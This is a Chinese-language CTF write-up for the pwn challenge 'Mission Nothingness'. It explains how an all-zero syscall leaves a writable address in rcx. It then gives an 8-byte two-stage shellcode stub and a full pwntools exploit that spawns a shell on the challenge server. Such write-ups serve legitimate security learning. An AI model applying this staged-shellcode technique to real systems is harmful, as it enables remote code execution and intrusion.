---
title: "Mission Nothingness｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week2，Mission Nothingness 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week2"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 8
challenge: "Mission Nothingness"
discipline: "Pwn"
week: "Week2"
ShowToc: true
ShowPostNavLinks: true
---

看寄存器是r开头所以是64位程序，IDA基址都写的是偏移值所以开PIE了，分析一下伪代码

这题我们有整整八字节的巨大空间去将我们的伟大之作写入新开的可执行页：

![Mission Nothingness 解题截图 1](afce2222b59d531cf259dfe96d7c3e92.png)

我们又发现了这么个雷霆大归零会在执行我们的shellcode前被执行

![Mission Nothingness 解题截图 2](cc7676467da6de215a45a92d52293ac8.png)

答案显而易见，这题考的是全0系统调用，这里就不得不提64位系统调用和函数调用的区别以及为什么有这个区别了，函数调用的寄存器用的是rdi,rsi,rdx,rcx,r8,r9，系统调用用的寄存器是rdi,rsi,rdx,r10,r8,r9，为什么存在这个差异？因为系统调用的时候返回地址会被写在rcx（学过SROP的小伙伴们应该还会了解到其同时把 `rflags` 存进 `r11`），而函数调用的返回地址写在栈上，所以全0系统调用并不是简单的调用一个滚木read，其还改变了rcx，而用这个rcx，我们可以获得一个巨大的可写页地址。

所以8字节shellcode为：

```python
syscall        ; ① read(0,0,0)=0 空转;副作用 rcx = 0x400002
mov esi, ecx   ; 
mov dl, 0xff   ; 
syscall        ; read(0, 0x400002, 0xff) 
```

机器码 0f 05 89 ce b2 ff 0f 05,正好 8 字节,而这个shellcode执行完等待我们的将是越过虚无后最初也是最终的自由。

什么？想用shellcraft()？修栈去吧，给rsp设个值防止push写道未映射地址爆出段错误

exp：

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
e = ELF('./pwn')

stub = asm('''
    syscall
    mov esi, ecx
    mov dl, 0xff
    syscall
''')

pad = asm('nop') * 6

fix_rsp = asm('mov esp, 0x400900')

stage2 = asm(shellcraft.sh())

io = remote('nc1.ctfplus.cn', 36861)

io.send(stub)
io.send(pad + fix_rsp + stage2)

io.interactive()
```
